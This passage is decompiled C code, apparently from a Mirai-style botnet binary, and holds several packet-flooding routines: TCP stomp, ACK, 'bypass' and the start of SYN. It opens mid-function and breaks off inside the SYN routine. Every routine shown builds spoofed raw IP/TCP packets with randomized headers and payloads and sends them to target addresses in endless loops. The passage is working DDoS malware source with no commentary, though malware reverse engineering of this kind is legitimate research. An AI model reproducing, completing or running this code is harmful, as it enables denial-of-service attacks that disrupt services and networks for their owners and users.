               (ushort)((uint)((iVar17 + 0x80000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar17 + 0x80000) >> 0x18);
          *(ushort *)(pbVar23 + 0x2c) =
               (ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(ushort *)(pbVar23 + 0x2e) =
               (ushort)((uVar2 << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
          local_7c = iVar15 + 8;
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar17 = local_2c[0] * 0x18 + param_2;
          pvVar18 = *(void **)((int)pvVar11 + local_2c[0] * 4);
          if (*(byte *)(iVar17 + 0x14) < 0x20) {
            uVar13 = *(uint *)(iVar17 + 0x10);
            uVar12 = rand_next();
            uVar12 = (uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                     uVar13 << 0x18) + (uVar12 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
            *(uint *)((int)pvVar18 + 0x10) =
                 uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                 uVar12 * 0x1000000;
            if (iVar16 != -1) goto LAB_0000b53c;
LAB_0000b690:
            uVar20 = rand_next();
            *(undefined4 *)((int)pvVar18 + 0xc) = uVar20;
            if (uVar3 != 0xffff) goto LAB_0000b54c;
LAB_0000b6a8:
            sVar10 = rand_next();
            *(short *)((int)pvVar18 + 4) = sVar10;
            *(ushort *)((int)pvVar18 + 0x1c) = ~(sVar10 - 1000U);
            if (uVar1 != 0xffff) goto LAB_0000b558;
LAB_0000b6d0:
            uVar9 = rand_next();
            *(undefined2 *)((int)pvVar18 + 0x2c) = uVar9;
            if (uVar2 != 0xffff) goto LAB_0000b564;
LAB_0000b6e4:
            uVar9 = rand_next();
            uVar20 = extraout_r3;
            if (cVar8 != '\0') {
              uVar20 = *(undefined4 *)((int)pvVar18 + 0x10);
            }
            *(undefined2 *)((int)pvVar18 + 0x2e) = uVar9;
            if (cVar8 == '\0') goto LAB_0000b700;
            *(undefined4 *)((int)pvVar18 + 0x28) = uVar20;
          }
          else {
            if (iVar16 == -1) goto LAB_0000b690;
LAB_0000b53c:
            if (uVar3 == 0xffff) goto LAB_0000b6a8;
LAB_0000b54c:
            if (uVar1 == 0xffff) goto LAB_0000b6d0;
LAB_0000b558:
            if (uVar2 == 0xffff) goto LAB_0000b6e4;
LAB_0000b564:
            if (cVar8 == '\0') {
LAB_0000b700:
              uVar20 = rand_next();
              *(undefined4 *)((int)pvVar18 + 0x28) = uVar20;
            }
            else {
              *(undefined4 *)((int)pvVar18 + 0x28) = *(undefined4 *)((int)pvVar18 + 0x10);
            }
          }
          if (cVar7 != '\0') {
            rand_str((int)pvVar18 + 0x34,iVar15);
          }
          *(undefined2 *)((int)pvVar18 + 10) = 0;
          uVar9 = checksum_generic(pvVar18,0x14);
          *(undefined2 *)((int)pvVar18 + 10) = uVar9;
          *(undefined2 *)((int)pvVar18 + 0x22) = 0;
          uVar9 = checksum_generic((int)pvVar18 + 0x18,0x14);
          *(undefined2 *)((int)pvVar18 + 0x22) = uVar9;
          *(undefined2 *)((int)pvVar18 + 0x32) = 0;
          uVar9 = checksum_tcpudp((int)pvVar18 + 0x18,(int)pvVar18 + 0x2c,
                                  *(undefined2 *)((int)pvVar18 + 0x30),local_7c);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)pvVar18 + 0x10);
          *(undefined2 *)((int)pvVar18 + 0x32) = uVar9;
          *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          sendto(__fd,pvVar18,iVar15 + 0x34,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_stomp @ 0000b754 ----

void attack_tcp_stomp(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  void *pvVar14;
  void *pvVar15;
  uint uVar16;
  uint uVar17;
  int __fd;
  int iVar18;
  time_t tVar19;
  time_t tVar20;
  int extraout_r1;
  undefined4 uVar21;
  ushort uVar22;
  int iVar23;
  byte *pbVar24;
  void *pvVar25;
  byte *pbVar26;
  sockaddr *__addr;
  int local_158;
  undefined1 auStack_150 [20];
  ushort local_13c;
  byte local_12f;
  sockaddr sStack_50;
  sockaddr local_40;
  socklen_t local_30;
  int local_2c [2];
  
  pvVar14 = calloc(param_1,0x10);
  pvVar15 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar11 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  local_158 = attack_get_opt_int(param_3,param_4,0,0x300);
  uVar16 = attack_get_opt_int(param_3,param_4,0x1a,1);
  uVar16 = uVar16 & 0xffff;
  uVar17 = attack_get_opt_int(param_3,param_4,0x1b,1);
  pbVar26 = (byte *)(uVar17 & 0xffff);
  cVar10 = attack_get_opt_int(param_3,param_4,1,1);
  if (uVar16 != 1 || pbVar26 != (byte *)0x1) {
    uVar21 = rand_next();
    __aeabi_uidivmod(uVar21,(int)pbVar26 - uVar16);
    local_158 = extraout_r1 + uVar16;
  }
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar18 = socket(2,1,0);
          while (iVar18 != -1) {
            uVar16 = fcntl(iVar18,3,0);
            fcntl(iVar18,4,uVar16 | 0x800);
            local_40.sa_family = 2;
            iVar23 = local_2c[0] * 0x18 + param_2;
            if (*(byte *)(iVar23 + 0x14) < 0x20) {
              uVar17 = *(uint *)(iVar23 + 0x10);
              uVar16 = rand_next();
              uVar16 = (uVar17 >> 0x18 | (uVar17 & 0xff0000) >> 8 | (uVar17 & 0xff00) << 8 |
                       uVar17 << 0x18) + (uVar16 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              local_40.sa_data._2_4_ =
                   uVar16 >> 0x18 | (uVar16 & 0xff0000) >> 8 | (uVar16 & 0xff00) << 8 |
                   uVar16 * 0x1000000;
            }
            else {
              local_40.sa_data._2_4_ = *(uint *)(iVar23 + 0x10);
            }
            if (uVar12 == 0xffff) {
              local_40.sa_data._0_2_ = rand_next();
            }
            else {
              local_40.sa_data._0_2_ = uVar12 >> 8 | uVar12 << 8;
            }
            connect(iVar18,&local_40,0x10);
            tVar19 = time((time_t *)0x0);
            do {
              local_30 = 0x10;
              uVar16 = recvfrom(__fd,auStack_150,0x100,0x4000,&sStack_50,&local_30);
              iVar23 = local_2c[0];
              if (uVar16 == 0xffffffff) {
                return;
              }
              if ((0x28 < uVar16 && sStack_50.sa_data._2_4_ == local_40.sa_data._2_4_) &&
                 (local_13c == local_40.sa_data._0_2_)) {
                if ((local_12f & 0x12) == 0x12) {
                  *(undefined4 *)((int)pvVar14 + local_2c[0] * 0x10) = local_40.sa_data._2_4_;
                  uVar16 = *(uint *)(pbVar26 + 4);
                  *(uint *)((int)pvVar14 + local_2c[0] * 0x10 + 4) =
                       uVar16 >> 0x18 | (uVar16 & 0xff0000) >> 8 | (uVar16 & 0xff00) << 8 |
                       uVar16 << 0x18;
                  uVar16 = *(uint *)(pbVar26 + 8);
                  uVar13 = *(undefined2 *)(pbVar26 + 2);
                  *(ushort *)((int)pvVar14 + local_2c[0] * 0x10 + 0xe) = local_13c;
                  *(undefined2 *)((int)pvVar14 + local_2c[0] * 0x10 + 0xc) = uVar13;
                  *(uint *)((int)pvVar14 + local_2c[0] * 0x10 + 8) =
                       uVar16 >> 0x18 | (uVar16 & 0xff0000) >> 8 | (uVar16 & 0xff00) << 8 |
                       uVar16 << 0x18;
                  pvVar25 = malloc(local_158 + 0x28U);
                  *(void **)((int)pvVar15 + iVar23 * 4) = pvVar25;
                  pbVar24 = *(byte **)((int)pvVar15 + local_2c[0] * 4);
                  *pbVar24 = *pbVar24 & 0x4f | 0x40;
                  iVar18 = (local_158 + 0x28U) * 0x10000;
                  uVar22 = (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
                  *pbVar24 = *pbVar24 & 0xf5 | 5;
                  pbVar24[1] = bVar1;
                  *(ushort *)(pbVar24 + 4) = uVar11 >> 8 | uVar11 << 8;
                  *(ushort *)(pbVar24 + 2) = uVar22;
                  if (cVar3 != '\0') {
                    uVar22 = 0x40;
                  }
                  pbVar24[8] = bVar2;
                  pbVar24[9] = 6;
                  if (cVar3 != '\0') {
                    *(ushort *)(pbVar24 + 6) = uVar22;
                  }
                  *(undefined4 *)(pbVar24 + 0xc) = *DAT_0000bf64;
                  *(undefined4 *)(pbVar24 + 0x10) =
                       *(undefined4 *)((int)pvVar14 + local_2c[0] * 0x10);
                  uVar21 = *(undefined4 *)((int)pvVar14 + local_2c[0] * 0x10 + 8);
                  *(undefined2 *)(pbVar24 + 0x14) =
                       *(undefined2 *)((int)pvVar14 + local_2c[0] * 0x10 + 0xc);
                  pbVar26 = pbVar24 + 0x14;
                  *(undefined4 *)(pbVar24 + 0x18) = uVar21;
                  uVar21 = *(undefined4 *)((int)pvVar14 + local_2c[0] * 0x10 + 4);
                  uVar13 = *(undefined2 *)((int)pvVar14 + local_2c[0] * 0x10 + 0xe);
                  pbVar24[0x21] = pbVar24[0x21] | 1;
                  *(undefined2 *)(pbVar24 + 0x16) = uVar13;
                  *(undefined4 *)(pbVar24 + 0x1c) = uVar21;
                  pbVar24[0x20] = pbVar24[0x20] & 0x8f | 0x80;
                  pbVar24[0x21] = pbVar24[0x21] | 0x10;
                  uVar13 = rand_next();
                  pbVar24[0x21] = pbVar24[0x21] & 0xdf | (bVar4 & 1) << 5;
                  pbVar24[0x21] = pbVar24[0x21] & 0xef | (bVar5 & 1) << 4;
                  pbVar24[0x21] = pbVar24[0x21] & 0xf7 | (bVar6 & 1) << 3;
                  pbVar24[0x21] = pbVar24[0x21] & 0xfb | (bVar7 & 1) << 2;
                  pbVar24[0x21] = pbVar24[0x21] & 0xfd | (bVar8 & 1) << 1;
                  pbVar24[0x21] = bVar9 & 1 | pbVar24[0x21] & 0xfe;
                  *(undefined2 *)(pbVar24 + 0x22) = uVar13;
                  rand_str(pbVar24 + 0x28,local_158);
                  goto LAB_0000bb34;
                }
                if ((local_12f & 5) != 0) break;
              }
              tVar20 = time((time_t *)0x0);
            } while (tVar20 - tVar19 < 0xb);
            close(iVar18);
            iVar18 = socket(2,1,0);
          }
LAB_0000bb34:
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      uVar16 = local_158 * 0x10000 + 0x140000;
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            pvVar25 = *(void **)((int)pvVar15 + local_2c[0] * 4);
            if (uVar11 == 0xffff) {
              uVar13 = rand_next();
              *(undefined2 *)((int)pvVar25 + 4) = uVar13;
            }
            if (cVar10 != '\0') {
              rand_str((int)pvVar25 + 0x28,local_158);
            }
            *(undefined2 *)((int)pvVar25 + 10) = 0;
            uVar13 = checksum_generic(pvVar25,0x14);
            iVar18 = *(int *)((int)pvVar14 + local_2c[0] * 0x10 + 4);
            uVar17 = iVar18 << 0x10;
            *(int *)((int)pvVar14 + local_2c[0] * 0x10 + 4) = iVar18 + 1;
            *(uint *)((int)pvVar25 + 0x18) = uVar17 >> 8 & 0xff00 | uVar17 >> 0x18;
            uVar17 = *(int *)((int)pvVar14 + local_2c[0] * 0x10 + 8) << 0x10;
            *(uint *)((int)pvVar25 + 0x1c) = uVar17 >> 8 & 0xff00 | uVar17 >> 0x18;
            *(undefined2 *)((int)pvVar25 + 10) = uVar13;
            *(undefined2 *)((int)pvVar25 + 0x24) = 0;
            uVar13 = checksum_tcpudp(pvVar25,(int)pvVar25 + 0x14,
                                     uVar16 * 0x100 >> 0x10 | uVar16 >> 0x18,local_158 + 0x14);
            *(undefined2 *)((int)pvVar25 + 0x24) = uVar13;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar25 + 0x16);
            sendto(__fd,pvVar25,local_158 + 0x28,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_ack @ 0000bf68 ----
void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  undefined2 uVar11;
  void *pvVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  void *pvVar21;
  uint uVar22;
  byte extraout_r3;
  byte bVar23;
  undefined4 uVar24;
  uint uVar25;
  byte *pbVar26;
  sockaddr *__addr;
  int local_8c;
  int local_2c [2];
  
  pvVar12 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar13 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar14 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar10 = attack_get_opt_int(param_3,param_4,1,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000c65c);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar20 != -1) {
      local_2c[0] = 0;
      if (param_1 == 0) {
        local_8c = iVar18 << 0x10;
      }
      else {
        local_8c = iVar18 * 0x10000;
        do {
          iVar20 = local_2c[0];
          pvVar21 = calloc(0x5e6,1);
          *(void **)((int)pvVar12 + iVar20 * 4) = pvVar21;
          pbVar26 = *(byte **)((int)pvVar12 + local_2c[0] * 4);
          *pbVar26 = *pbVar26 & 0x4f | 0x40;
          *pbVar26 = *pbVar26 & 0xf5 | 5;
          pbVar26[1] = bVar1;
          if (cVar3 != '\0') {
            pbVar26[6] = 0x40;
            pbVar26[7] = 0;
          }
          pbVar26[8] = bVar2;
          pbVar26[9] = 6;
          *(int *)(pbVar26 + 0xc) = iVar19;
          uVar24 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar26 + 2) =
               (ushort)((uint)((local_8c + 0x280000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(local_8c + 0x280000) >> 0x18);
          *(ushort *)(pbVar26 + 4) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(undefined4 *)(pbVar26 + 0x10) = uVar24;
          *(ushort *)(pbVar26 + 0x14) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar26[0x20] = pbVar26[0x20] & 0x5f | 0x50;
          pbVar26[0x21] = pbVar26[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar26 + 0x18) =
               (uint)(iVar16 << 0x18) >> 0x10 | (uint)(iVar16 << 0x10) >> 0x18;
          *(ushort *)(pbVar26 + 0x16) =
               (ushort)(((uVar15 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar15 >> 8);
          pbVar26[0x21] = pbVar26[0x21] & 0xef | (bVar5 & 1) << 4;
          pbVar26[0x21] = pbVar26[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar26[0x21] = pbVar26[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar26[0x21] = pbVar26[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar26[0x21] = bVar9 & 1 | pbVar26[0x21] & 0xfe;
          uVar11 = rand_next();
          bVar23 = extraout_r3;
          if (bVar6 != 0) {
            bVar23 = pbVar26[0x21] | 8;
          }
          *(undefined2 *)(pbVar26 + 0x22) = uVar11;
          if (bVar6 != 0) {
            pbVar26[0x21] = bVar23;
          }
          rand_str(pbVar26 + 0x28,iVar18);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar20 = local_2c[0] * 0x18 + param_2;
            pvVar21 = *(void **)((int)pvVar12 + local_2c[0] * 4);
            if (*(byte *)(iVar20 + 0x14) < 0x20) {
              uVar25 = *(uint *)(iVar20 + 0x10);
              uVar22 = rand_next();
              uVar22 = (uVar25 >> 0x18 | (uVar25 & 0xff0000) >> 8 | (uVar25 & 0xff00) << 8 |
                       uVar25 << 0x18) + (uVar22 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar21 + 0x10) =
                   uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                   uVar22 * 0x1000000;
            }
            if (iVar19 == -1) {
              uVar24 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0xc) = uVar24;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar11 = rand_next();
              *(undefined2 *)((int)pvVar21 + 4) = uVar11;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar11 = rand_next();
              *(undefined2 *)((int)pvVar21 + 0x14) = uVar11;
            }
            if ((uVar15 & 0xffff) == 0xffff) {
              uVar11 = rand_next();
              *(undefined2 *)((int)pvVar21 + 0x16) = uVar11;
            }
            if (iVar16 == 0xffff) {
              uVar24 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0x18) = uVar24;
            }
            if (iVar17 == 0xffff) {
              uVar24 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0x1c) = uVar24;
            }
            if (cVar10 != '\0') {
              rand_str((int)pvVar21 + 0x28,iVar18);
            }
            *(undefined2 *)((int)pvVar21 + 10) = 0;
            uVar11 = checksum_generic(pvVar21,0x14);
            *(undefined2 *)((int)pvVar21 + 10) = uVar11;
            *(undefined2 *)((int)pvVar21 + 0x24) = 0;
            uVar11 = checksum_tcpudp(pvVar21,(int)pvVar21 + 0x14,
                                     (local_8c + 0x140000U) * 0x100 >> 0x10 |
                                     local_8c + 0x140000U >> 0x18,iVar18 + 0x14);
            *(undefined2 *)((int)pvVar21 + 0x24) = uVar11;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar21 + 0x16);
            sendto(__fd,pvVar21,iVar18 + 0x28,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_bypass @ 0000c660 ----
void attack_tcp_bypass(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  ushort uVar21;
  undefined4 uVar22;
  byte *pbVar23;
  uint uVar24;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000cd08);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar18 = local_2c[0];
          pvVar19 = calloc(0x80,1);
          *(void **)((int)pvVar11 + iVar18 * 4) = pvVar19;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          uVar21 = (ushort)bVar2;
          if (cVar3 != '\0') {
            uVar21 = 0x40;
          }
          pbVar23[9] = 6;
          if (cVar3 != '\0') {
            *(ushort *)(pbVar23 + 6) = uVar21;
          }
          *(int *)(pbVar23 + 0xc) = iVar17;
          uVar22 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          *(undefined4 *)(pbVar23 + 0x10) = uVar22;
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar20 = rand_next();
          iVar18 = ((uVar20 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2d] = 2;
          uVar22 = rand_next();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar22;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = local_2c[0] * 0x18 + param_2;
            pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar18 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar18 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar19 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0xc) = uVar22;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x18) = uVar22;
            }
            if (iVar16 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x1c) = uVar22;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar19 + 10) = 0;
            uVar10 = checksum_generic(pvVar19,0x14);
            *(undefined2 *)((int)pvVar19 + 10) = uVar10;
            *(undefined2 *)((int)pvVar19 + 0x24) = 0;
            uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x2800,0x28);
            *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
            sendto(__fd,pvVar19,0x3c,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_syn @ 0000cd0c ----
void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  ushort uVar21;
  undefined4 uVar22;
  byte *pbVar23;
  uint uVar24;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000d3b4);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
